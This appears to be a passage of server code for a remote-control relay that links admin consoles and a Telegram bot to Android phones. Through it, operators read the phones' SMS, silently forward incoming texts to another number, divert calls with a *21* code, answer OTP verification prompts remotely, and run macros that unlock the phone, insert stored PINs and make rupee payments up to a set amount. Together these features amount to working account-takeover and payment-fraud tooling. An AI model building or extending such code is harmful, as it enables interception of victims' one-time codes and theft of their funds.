        sendRuns(ws)
        sendSecrets(ws)
        broadcastAdmins()
        for (const recording of recordingSessions.values()) {
          send(ws, {
            t: 'recordingState',
            deviceId: recording.deviceId,
            recording: true,
            sessionId: recording.id,
            ownerId: recording.ownerId,
            ownerName: recording.ownerName,
            label:
              recording.appLabel ??
              recording.name ??
              recording.appPackage ??
              'recording'
          })
        }
        for (const pending of pendingPrompts.values()) {
          send(ws, pending.message)
        }
        broadcastActivity('connected', {
          admin: connection,
          excludeAdminId: connection.id
        })
        log(`admin connected: ${connection.name}`)
        return
      }

      if (role === 'device') {
        if (!safeEqual(String(msg.token ?? ''), DEVICE_TOKEN)) {
          fail('bad device token')
          ws.close(4003, 'bad device token')
          return
        }
        const id = msg.deviceId ? String(msg.deviceId) : ''
        if (!id) {
          fail('deviceId required')
          ws.close()
          return
        }
        deviceId = id
        const existing = devices.get(id)
        const device: DeviceRecord = {
          ws,
          id,
          name: msg.name ?? existing?.name ?? id,
          model: msg.model ?? existing?.model,
          android: msg.android ?? existing?.android,
          agent: msg.agent ?? existing?.agent,
          online: true,
          lastSeen: Date.now(),
          apps: existing?.apps ?? [],
          state: existing?.state,
          probes: existing?.probes ?? {},
          telephony: existing?.telephony,
          profile: existing?.profile
        }
        devices.set(id, device)
        const wasOnline = existing?.online ?? false
        smsNotifyCutoff.set(id, existing?.lastSeen ?? Date.now())
        telegramStore.upsertDevice({
          id,
          name: device.name,
          phoneNumber: device.profile?.phone
        })
        if (device.telephony) {
          telegramStore.syncSimCards(id, toTelegramSims(device.telephony))
        }
        const telegramDevice = telegramStore.getDevice(id)?.device
        if (!wasOnline && telegramDevice) {
          telegramBot.notifyDeviceConnected(telegramDevice).catch((error: any) =>
            log('telegram connect notification failed', error?.message || error)
          )
        }
        // The same device may reconnect before its old socket notices the drop.
        // Drop the stale socket so it cannot linger or race the new one.
        if (existing && existing.ws !== ws) {
          try {
            existing.ws.terminate()
          } catch {
            // already closed
          }
        }
        send(ws, { t: 'helloOk', deviceId: id })
        broadcast({ t: 'device', device: summary(device) })
        log(`device connected: ${id}`)
        return
      }

      fail('unknown role')
      ws.close()
      return
    }

    if (role === 'device' && deviceId) {
      const device = devices.get(deviceId)
      if (!device || device.ws !== ws) return
      device.lastSeen = Date.now()

      switch (msg.t) {
        case 'apps':
          device.apps = Array.isArray(msg.apps) ? msg.apps : []
          broadcast({ t: 'apps', deviceId, apps: device.apps })
          break
        case 'state':
          device.state = msg.state
          broadcast({ t: 'state', deviceId, state: msg.state })
          break
        case 'snapshot':
          broadcast({ t: 'snapshot', ...msg, deviceId })
          break
        case 'probe': {
          const result = { ...msg.result, deviceId }
          if (result?.pkg) device.probes[result.pkg] = result
          broadcast({ t: 'probe', deviceId, result })
          break
        }
        case 'actionResult': {
          const meta = commandOwners.get(String(msg.cmdId ?? ''))
          const owner = findAdminById(meta?.adminId)
          if (owner && owner.ws.readyState === owner.ws.OPEN) {
            send(owner.ws, {
              t: 'actionResult',
              deviceId,
              ...msg,
              ...(msg.action || meta?.action
                ? { action: msg.action ?? meta?.action }
                : {})
            })
          }
          break
        }
        case 'profile': {
          const profile = msg.profile as AgentProfile | undefined
          if (profile?.name && profile?.phone) {
            device.profile = {
              name: String(profile.name),
              phone: String(profile.phone),
              consentAt: Number(profile.consentAt) || Date.now(),
              termsVersion: Number(profile.termsVersion) || 1
            }
            broadcast({ t: 'profile', deviceId, profile: device.profile })
            telegramStore.upsertDevice({
              id: deviceId,
              name: device.name,
              phoneNumber: device.profile.phone
            })
            syncProfileForm(deviceId, device.profile)
          }
          break
        }
        case 'telephony': {
          const telephony: TelephonyInfo = {
            sims: Array.isArray(msg.sims) ? msg.sims : [],
            permissions: msg.permissions ?? {
              readSms: false,
              sendSms: false,
              readPhoneState: false,
              readPhoneNumbers: false,
              callPhone: false
            },
            error: msg.error ?? null
          }
          device.telephony = telephony
          broadcast({ t: 'telephony', deviceId, ...telephony })
          telegramStore.syncSimCards(deviceId, toTelegramSims(telephony))
          break
        }
        case 'smsList': {
          const messages: SmsRecord[] = Array.isArray(msg.messages)
            ? msg.messages
            : []
          broadcast({
            t: 'smsList',
            deviceId,
            messages,
            error: msg.error ?? null
          })
          const added = telegramStore.syncSMS(
            deviceId,
            messages.map((message) => toTelegramSms(deviceId ?? '', message))
          )
          const telegramData = telegramStore.getDevice(deviceId)
          if (telegramData) {
            let notified = 0
            const forwarding = telegramData.forwarding
            const cutoff = (smsNotifyCutoff.get(deviceId) ?? 0) - 2000
            for (const sms of added) {
              if (sms.type !== 'incoming') continue
              if (sms.timestamp.getTime() < cutoff) continue
              if (notified < 20) {
                notified++
                telegramBot
                  .notifyNewSMS(
                    telegramData.device.name,
                    sms,
                    telegramData.device
                  )
                  .catch((error: any) =>
                    log('telegram SMS notification failed', error?.message || error)
                  )
              }
              if (forwarding.smsEnabled && forwarding.smsForwardTo) {
                sendDeviceCommand(deviceId, 'smsSend', {
                  to: forwarding.smsForwardTo,
                  body: `From: ${sms.sender}\n${sms.message}`,
                  subId: forwarding.smsSubscriptionId ?? -1,
                  requestId: `fwd-${randomUUID()}`
                })
              }
            }
          }
          break
        }
        case 'smsSendResult': {
          const payload = { ...msg, t: 'smsSendResult' as const, deviceId }
          const meta = commandOwners.get(String(msg.cmdId ?? ''))
          const owner = findAdminById(meta?.adminId)
          if (owner && owner.ws.readyState === owner.ws.OPEN) send(owner.ws, payload)
          else if (!meta) broadcast(payload)
          const to = String(msg.to ?? '')
          const explicitRequestId =
            typeof msg.requestId === 'string' ? msg.requestId : undefined
          if (explicitRequestId) {
            removeTelegramSms(deviceId, to, explicitRequestId)
            telegramBot.handleAutoSmsSendResult(
              explicitRequestId,
              !!msg.ok,
              msg.error ? String(msg.error) : undefined
            )
          } else {
            const pending = removeTelegramSms(deviceId, to)
            if (pending) {
              telegramBot.handleAutoSmsSendResult(
                pending.requestId,
                !!msg.ok,
                msg.error ? String(msg.error) : undefined
              )
            }
          }
          break
        }
        case 'ussdResult': {
          const payload = { ...msg, t: 'ussdResult' as const, deviceId }
          const meta = commandOwners.get(String(msg.cmdId ?? ''))
          const owner = findAdminById(meta?.adminId)
          if (owner && owner.ws.readyState === owner.ws.OPEN) send(owner.ws, payload)
          else if (!meta) broadcast(payload)
          break
        }
        case 'recordEvent': {
          const sessionId = msg.sessionId ? String(msg.sessionId) : ''
          const session = sessionId ? recordingSessions.get(sessionId) : undefined
          if (session && session.deviceId === deviceId) {
            session.events.push(msg.event as RecordEvent)
          }
          broadcast({
            t: 'recordEvent',
            deviceId,
            event: msg.event,
            ...(sessionId ? { sessionId } : {})
          })
          break
        }
        case 'recordingState': {
          const sid = msg.sessionId ? String(msg.sessionId) : ''
          const session = sid
            ? recordingSessions.get(sid)
            : [...recordingSessions.values()].find(
                (candidate) => candidate.deviceId === deviceId
              )
          broadcast({
            t: 'recordingState',
            deviceId,
            recording: !!msg.recording,
            ...(sid ? { sessionId: sid } : {}),
            ...(session
              ? {
                  ownerId: session.ownerId,
                  ownerName: session.ownerName,
                  label:
                    session.appLabel ??
                    session.name ??
                    session.appPackage ??
                    'recording'
                }
              : {})
          })
          if (!msg.recording && session) {
            setTimeout(() => finalizeSession(session), 500)
          }
          break
        }
        case 'prompt': {
          const runId = String(msg.runId ?? '')
          const run = runs.get(runId)
          const promptId = String(msg.promptId ?? '')
          const kind: PromptMessage['kind'] = msg.kind === 'text' ? 'text' : 'otp'
          const message: PromptMessage = {
            t: 'prompt',
            deviceId,
            runId,
            promptId,
            kind,
            message: String(msg.message ?? ''),
            ...(run?.ownerId ? { ownerId: run.ownerId } : {}),
            ...(run?.ownerName ? { ownerName: run.ownerName } : {})
          }
          if (promptId) {
            pendingPrompts.set(promptId, { message, createdAt: Date.now() })
            resolvedPrompts.delete(promptId)
          }
          broadcast(message)
          break
        }
        case 'runStarted': {
          const run: RunRecord = runs.get(msg.runId) ?? {
            id: msg.runId,
            macroId: msg.macroId ?? '',
            macroName: msg.macroName ?? 'macro',
            deviceId,
            status: 'running',
            startedAt: msg.startedAt ?? Date.now(),
            steps: []
          }
          run.status = 'running'
          run.startedAt = msg.startedAt ?? run.startedAt
          runs.set(run.id, run)
          broadcast({ t: 'runStarted', run })
          break
        }
        case 'runStep': {
          const run = runs.get(msg.runId)
          if (!run) break
          const step = msg.step as RunStep
          if (step.snapshot) {
            step.snapshot = { ...step.snapshot, t: 'snapshot', deviceId } as any
          }
          const existing = run.steps.findIndex((s) => s.i === step.i)
          if (existing >= 0) run.steps[existing] = step
          else run.steps.push(step)
          run.steps.sort((a, b) => a.i - b.i)
          broadcast({ t: 'runStep', runId: run.id, step })
          break
        }
        case 'runFinished': {
          const run = runs.get(msg.runId)
          if (!run) break
          run.status = msg.status ?? 'failed'
          run.finishedAt = msg.finishedAt ?? Date.now()
          for (const [promptId, pending] of pendingPrompts) {
            if (pending.message.runId !== run.id) continue
            pendingPrompts.delete(promptId)
            resolvedPrompts.set(promptId, Date.now())
            broadcast({ t: 'promptResolved', promptId, deviceId })
          }
          broadcast({ t: 'runFinished', run })
          break
        }
        default:
          break
      }
      return
    }

    if (role === 'admin' && admin) {
      const adminConn: AdminConnection = admin
      if (msg.t === 'macroList') {
        sendMacros(ws)
        return
      }

      if (msg.t === 'macroSave') {
        const incoming = msg.macro as Macro
        if (!incoming?.name || !Array.isArray(incoming.steps)) {
          fail('invalid macro', { code: 'macroInvalid' })
          return
        }
        const existing = incoming.id ? macros.get(incoming.id) : undefined
        if (incoming.id) {
          if (!existing) {
            fail(
              'This macro was deleted by another admin. Save it as a new macro.',
              { code: 'macroDeleted' }
            )
            return
          }
          if (incoming.updatedAt == null) {
            fail('Reload this macro before saving.', { code: 'macroConflict' })
            return
          }
          if (existing.updatedAt !== incoming.updatedAt) {
            fail(
              `This macro was changed by ${
                existing.updatedBy ?? 'another admin'
              } since you loaded it. Reload it before saving.`,
              { code: 'macroConflict' }
            )
            return
          }
        }
        const now = Date.now()
        const macro: Macro = {
          ...incoming,
          id: incoming.id || randomUUID(),
          createdAt: existing?.createdAt ?? incoming.createdAt ?? now,
          updatedAt: now,
          updatedBy: adminConn.name
        }
        macros.set(macro.id, macro)
        saveMacros()
        broadcast({
          t: 'macroSaved',
          macro,
          by: adminRef(adminConn)
        })
        broadcast({ t: 'macros', macros: [...macros.values()] })
        return
      }

      if (msg.t === 'macroDelete') {
        const id = String(msg.macroId ?? '')
        const macro = id ? macros.get(id) : undefined
        if (id) macros.delete(id)
        if (macro) {
          saveMacros()
          broadcast({
            t: 'macroDeleted',
            macroId: id,
            name: macro.name,
            by: adminRef(adminConn)
          })
        }
        broadcast({ t: 'macros', macros: [...macros.values()] })
        return
      }

      if (msg.t === 'secretList') {
        sendSecrets(ws)
        return
      }

      if (msg.t === 'secretSave') {
        const name = String(msg.name ?? '').trim()
        const value = String(msg.value ?? '')
        if (!name || !value) {
          fail('secret name and value required')
          return
        }
        if ([...secrets.values()].some((secret) => secret.name === name)) {
          fail(`secret already exists: ${name}`)
          return
        }
        const encrypted = encryptSecret(value)
        const secret: StoredSecret = {
          id: randomUUID(),
          name,
          createdAt: Date.now(),
          ...encrypted
        }
        secrets.set(secret.id, secret)
        saveSecrets()
        broadcast({
          t: 'secretSaved',
          secret: secretInfo(secret),
          by: adminRef(adminConn)
        })
        broadcast({
          t: 'secrets',
          secrets: [...secrets.values()].map(secretInfo)
        })
        return
      }

      if (msg.t === 'secretReveal') {
        const id = String(msg.secretId ?? '')
        const secret = secrets.get(id)
        if (!secret) {
          fail('secret not found')
          return
        }
        send(ws, {
          t: 'secretRevealed',
          secretId: secret.id,
          name: secret.name,
          value: decryptSecret(secret)
        })
        broadcastActivity('revealed secret “' + secret.name + '”', {
          admin: adminConn,
          excludeAdminId: adminConn.id
        })
        log(`secret revealed: ${secret.name}`)
        return
      }

      if (msg.t === 'secretDelete') {
        const id = String(msg.secretId ?? '')
        const secret = id ? secrets.get(id) : undefined
        if (id) secrets.delete(id)
        saveSecrets()
        if (secret) {
          broadcastActivity(`deleted secret “${secret.name}”`, {
            admin: adminConn
          })
        }
        broadcast({
          t: 'secrets',
          secrets: [...secrets.values()].map(secretInfo)
        })
        return
      }

      if (msg.t === 'cmd') {
        const target = msg.deviceId ? devices.get(String(msg.deviceId)) : undefined
        const cmdId = String(msg.cmdId || randomUUID())
        const action = String(msg.action ?? '')
        if (!target || !target.online) {
          fail(`device offline: ${msg.deviceId ?? '?'}`, {
            code: 'deviceOffline',
            cmdId,
            action
          })
          return
        }

        if (action === 'startRecording') {
          const sessionId = msg.sessionId ? String(msg.sessionId) : randomUUID()
          const existing = [...recordingSessions.values()].find(
            (session) => session.deviceId === target.id
          )
          if (existing && existing.ownerId !== adminConn.id) {
            fail(
              `${existing.ownerName} is already recording on ${target.name}.`,
              { code: 'recordingBusy', cmdId, action }
            )
            return
          }
          if (existing) finalizeSession(existing)

          const session: RecordingSession = {
            id: sessionId,
            deviceId: target.id,
            ownerId: adminConn.id,
            ownerName: adminConn.name,
            appPackage: msg.appPackage ? String(msg.appPackage) : undefined,
            appLabel: msg.appLabel ? String(msg.appLabel) : undefined,
            name: msg.name ? String(msg.name) : undefined,
            startedAt: Date.now(),
            events: []
          }
          recordingSessions.set(sessionId, session)
          forwardCommandToDevice(target, msg, adminConn, { sessionId })
          return
        }

        if (action === 'stopRecording') {
          const sessionId = msg.sessionId ? String(msg.sessionId) : ''
          const session = sessionId
            ? recordingSessions.get(sessionId)
            : [...recordingSessions.values()].find(
                (candidate) => candidate.deviceId === target.id
              )
          if (!session) {
            fail('No active recording to stop.', {
              code: 'noRecording',
              cmdId,
              action
            })
            return
          }
          if (session.ownerId !== adminConn.id) {
            const ownerOnline = findAdminById(session.ownerId)
            if (ownerOnline) {
              fail(
                `${session.ownerName} owns this recording on ${target.name}.`,
                { code: 'recordingOwned', cmdId, action }
              )
              return
            }
          }
          const activeSession = session
          forwardCommandToDevice(target, msg, adminConn, {
            sessionId: activeSession.id
          })
          // Let the stop command and any final events reach us first.
          setTimeout(() => finalizeSession(activeSession), 500)
          return
        }

        if (action === 'cancelRun') {
          const runId = String(msg.runId ?? '')
          const run = runs.get(runId)
          if (
            run &&
            run.status === 'running' &&
            run.ownerId &&
            run.ownerId !== adminConn.id &&
            findAdminById(run.ownerId)
          ) {
            fail(
              `${run.ownerName ?? 'Another admin'} owns this run.`,
              { code: 'runOwned', cmdId, action }
            )
            return
          }
          forwardCommandToDevice(target, msg, adminConn)
          broadcastActivity(`cancelled a run on ${target.name}`, {
            admin: adminConn,
            deviceId: target.id,
            excludeAdminId: adminConn.id
          })
          return
        }

        if (action === 'promptResult') {
          const promptId = String(msg.promptId ?? '')
          const pending = pendingPrompts.get(promptId)
          if (!pending && resolvedPrompts.has(promptId)) {
            fail(
              'This verification prompt was already answered by another admin.',
              { code: 'promptResolved', cmdId, action }
            )
            return
          }
          if (pending) {
            const ownerOnline = findAdminById(pending.message.ownerId)
            if (
              pending.message.ownerId &&
              pending.message.ownerId !== adminConn.id &&
              ownerOnline
            ) {
              fail(
                `${pending.message.ownerName ?? 'Another admin'} is answering this prompt.`,
                { code: 'promptOwned', cmdId, action }
              )
              return
            }
            if (
              pending.message.ownerId &&
              pending.message.ownerId !== adminConn.id
            ) {
              pending.message = {
                ...pending.message,
                ownerId: adminConn.id,
                ownerName: adminConn.name
              }
            }
            pendingPrompts.delete(promptId)
            resolvedPrompts.set(promptId, Date.now())
            broadcast({
              t: 'promptResolved',
              promptId,
              deviceId: pending.message.deviceId
            })
          }
          forwardCommandToDevice(target, msg, adminConn)
          broadcastActivity(`answered a verification prompt on ${target.name}`, {
            admin: adminConn,
            deviceId: target.id,
            excludeAdminId: adminConn.id
          })
          return
        }

        if (action === 'runMacro') {
          const rawParams =
            msg.params && typeof msg.params === 'object' ? msg.params : {}
          const activeRun = [...runs.values()].find(
            (candidate) =>
              candidate.deviceId === target.id &&
              candidate.status === 'running'
          )
          if (activeRun) {
            fail(
              activeRun.ownerName
                ? `${activeRun.ownerName} is already running “${activeRun.macroName}” on ${target.name}.`
                : `A macro is already running on ${target.name}.`,
              { code: 'runBusy', cmdId, action }
            )
            return
          }

          const macro = macros.get(String(msg.macroId))
          if (!macro) {
            const message = `unknown macro: ${msg.macroId}`
            fail(message, { code: 'runRejected', cmdId, action })
            failRun(
              target.id,
              String(msg.macroId ?? ''),
              'unknown macro',
              message,
              rawParams,
              adminConn
            )
            return
          }
          if (macro.recorded && macro.deviceId !== target.id) {
            const message = `recorded macro belongs to device ${macro.deviceId ?? 'unknown'}`
            fail(message, { code: 'runRejected', cmdId, action })
            failRun(
              target.id,
              macro.id,
              macro.name,
              message,
              rawParams,
              adminConn
            )
            return
          }
          const params = prepareMacroParams(macro, rawParams)

          if (macro.maxAmount != null) {
            const amount = Number(params.amount)
            let message: string | null = null
            if (!Number.isFinite(amount) || amount <= 0) {
              message = 'amount must be a positive number'
            } else if (amount > macro.maxAmount) {
              message =
                `amount ₹${amount} exceeds the macro limit of ₹${macro.maxAmount}`
            }
            if (message) {
              fail(message, { code: 'runRejected', cmdId, action })
              failRun(
                target.id,
                macro.id,
                macro.name,
                message,
                params,
                adminConn
              )
              return
            }
          }

          let resolvedMacro: Macro
          const preparedSteps: MacroStep[] = macro.steps.some(
            (step) => step.op === 'deviceUnlock'
          )
            ? macro.steps
            : [{ op: 'deviceUnlock' }, ...macro.steps]
          try {
            resolvedMacro = {
              ...macro,
              steps: preparedSteps.map((step) => {
                if (!step.secretRef) return step
                if (!stepConditionMet(step.when, params)) return step
                const resolvedRef = resolveMacroTemplate(
                  step.secretRef,
                  macro,
                  params
                ).trim()
                if (!resolvedRef) {
                  throw new Error(
                    `no PIN secret configured for ${JSON.stringify(
                      step.secretRef
                    )}`
                  )
                }
                const secret = [...secrets.values()].find(
                  (candidate) =>
                    candidate.name === resolvedRef ||
                    candidate.id === resolvedRef
                )
                if (!secret) throw new Error(`unknown secret: ${resolvedRef}`)
                return { ...step, secretRef: resolvedRef, text: decryptSecret(secret) }
              })
            }
          } catch (error) {
            const message = error instanceof Error ? error.message : String(error)
            fail(message, { code: 'runRejected', cmdId, action })
            failRun(
              target.id,
              macro.id,
              macro.name,
              message,
              params,
              adminConn
            )
            return
          }

          const runId = randomUUID()
          const run: RunRecord = {
            id: runId,
            macroId: macro.id,
            macroName: macro.name,
            deviceId: target.id,
            status: 'running',
            startedAt: Date.now(),
            steps: [],
            params,
            ownerId: adminConn.id,
            ownerName: adminConn.name
          }
          runs.set(runId, run)
          broadcast({ t: 'runStarted', run })
          forwardCommandToDevice(
            target,
            { t: 'cmd', cmdId, action: 'runMacro' },
            adminConn,
            {
              runId,
              macro: resolvedMacro,
              params
            }
          )
          return
        }

        forwardCommandToDevice(target, msg, adminConn)
        broadcastActivity(
          `on ${target.name}: ${commandSummary(action, msg)}`,
          {
            admin: adminConn,
            deviceId: target.id,
            excludeAdminId: adminConn.id
          }
        )
        return
      }
    }
  })

  ws.on('close', () => {
    admins.delete(ws)
    if (admin) {
      const leaving = admin
      broadcastAdmins()
      stopRecordingsForAdmin(leaving)
      broadcastActivity('disconnected', {
        admin: leaving,
        excludeAdminId: leaving.id
      })
      log(`admin disconnected: ${leaving.name}`)
    }
    if (deviceId) {
      const device = devices.get(deviceId)
      if (device && device.ws === ws) {
        device.online = false
        device.lastSeen = Date.now()
        broadcast({ t: 'device', device: summary(device) })
        telegramStore.setDeviceOffline(deviceId, 'disconnected')
        smsNotifyCutoff.delete(deviceId)
        failPendingTelegramSms(deviceId, 'Device disconnected')
        log(`device disconnected: ${deviceId}`)
      }
    }
  })

  ws.on('error', (error) => {
    log('ws error', error.message)
  })
})

// Wire Telegram bot callbacks for device control (SMS, sync, forwarding).
if (telegramBot.isActive()) {
  telegramBot.onSyncRequest = (deviceId: string) => {
    sendDeviceCommand(deviceId, 'telephonyInfo')
    sendDeviceCommand(deviceId, 'smsList', { limit: 200 })
    log(`[Telegram] Sync request sent to device ${deviceId}`)
  }

  telegramBot.onSendSms = (
    deviceId: string,
    recipientNumber: string,
    message: string,
    requestId: string,
    subscriptionId?: number
  ) => {
    queueTelegramSms(deviceId, recipientNumber, requestId)
    const sent = sendDeviceCommand(deviceId, 'smsSend', {
      to: recipientNumber,
      body: message,
      subId: subscriptionId ?? -1,
      requestId
    })
    if (!sent) {
      removeTelegramSms(deviceId, recipientNumber, requestId)
      telegramBot.handleAutoSmsSendResult(
        requestId,
        false,
        'Device is offline'
      )
    }
    log(
      `[Telegram] SMS send request sent to device ${deviceId}${
        subscriptionId && subscriptionId > 0
          ? ` (SIM: ${subscriptionId})`
          : ''
      }`
    )
  }

  telegramBot.onForwardingUpdate = (deviceId: string, config: any) => {
    const newConfig = telegramStore.updateForwarding(deviceId, config)
    if (!newConfig) return
    if (config && typeof config === 'object') {
      if (config.callsEnabled === true && newConfig.callsForwardTo) {
        const digits = normalizePhoneForMatch(newConfig.callsForwardTo)
        sendDeviceCommand(deviceId, 'callForward', {
          code: `*21*${digits}#`,
          subId: newConfig.callsSubscriptionId ?? -1
        })
      } else if (config.callsEnabled === false) {
        sendDeviceCommand(deviceId, 'callForward', {
          code: '#21#',
          subId: newConfig.callsSubscriptionId ?? -1
        })
      }
    }
    log(`[Telegram] Forwarding config updated for device ${deviceId}`)
  }
}

const heartbeat = setInterval(() => {
  for (const ws of wss.clients) {
    if (ws.readyState !== ws.OPEN) continue
    // Terminate sockets that missed the previous ping so the device list
    // reflects reality and the agent reconnects instead of looking online.
    if ((ws as any).isAlive === false) {
      ws.terminate()
      continue
    }
    ;(ws as any).isAlive = false
    ws.ping()
  }
  const now = Date.now()
  for (const [cmdId, owner] of commandOwners) {
    if (now - owner.ts > 30 * 60_000) commandOwners.delete(cmdId)
  }
  for (const [promptId, resolvedAt] of resolvedPrompts) {
    if (now - resolvedAt > 10 * 60_000) resolvedPrompts.delete(promptId)
  }
  for (const [promptId, pending] of pendingPrompts) {
    if (now - pending.createdAt > 10 * 60_000) pendingPrompts.delete(promptId)
  }
}, 30_000)

setInterval(() => {
  const now = Date.now()
  for (const [token, expires] of sessions) {
    if (expires < now) sessions.delete(token)
  }
}, 10 * 60 * 1000).unref()

server.listen(PORT, () => {
  log(`RC relay listening on http://0.0.0.0:${PORT}`)
  log(`WebSocket: ws://0.0.0.0:${PORT}/ws`)
  log(`Serving web build from ${WEB_DIST}`)
  log(`${macros.size} macro(s), ${runs.size} run(s) in memory`)
  log(`Telegram bot: ${telegramBot.isActive() ? 'enabled' : 'disabled'}`)
})

let shuttingDown = false
async function shutdown() {
  if (shuttingDown) return
  shuttingDown = true
  clearInterval(heartbeat)
  for (const device of devices.values()) device.ws.close()
  for (const admin of admins.keys()) admin.close()
  try {
    await telegramBot.stop()
  } catch (error) {
    log('telegram stop failed', error instanceof Error ? error.message : error)
  }
  server.close(() => process.exit(0))
  setTimeout(() => process.exit(1), 10_000).unref()
}

process.on('SIGINT', () => void shutdown())
process.on('SIGTERM', () => void shutdown())

process.on('unhandledRejection', (reason) => {
  log('unhandled promise rejection', reason)
})
process.on('uncaughtException', (error) => {
  log('uncaught exception', error)
})
